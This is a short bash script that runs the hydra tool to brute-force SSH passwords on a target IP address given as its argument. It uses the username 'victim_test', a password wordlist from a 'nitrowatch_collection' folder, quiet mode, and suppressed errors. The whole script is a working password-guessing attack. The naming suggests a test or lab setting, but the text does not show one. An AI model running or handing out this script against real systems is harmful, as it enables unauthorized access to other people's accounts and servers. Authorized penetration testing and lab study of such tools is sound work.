#!/bin/bash
VICTIM_IP=$1
hydra \
    -l victim_test \
    -P ~/nitrowatch_collection/wordlist.txt \
    -t 4 -f -q \
    ssh://$VICTIM_IP 2>/dev/null
exit 0
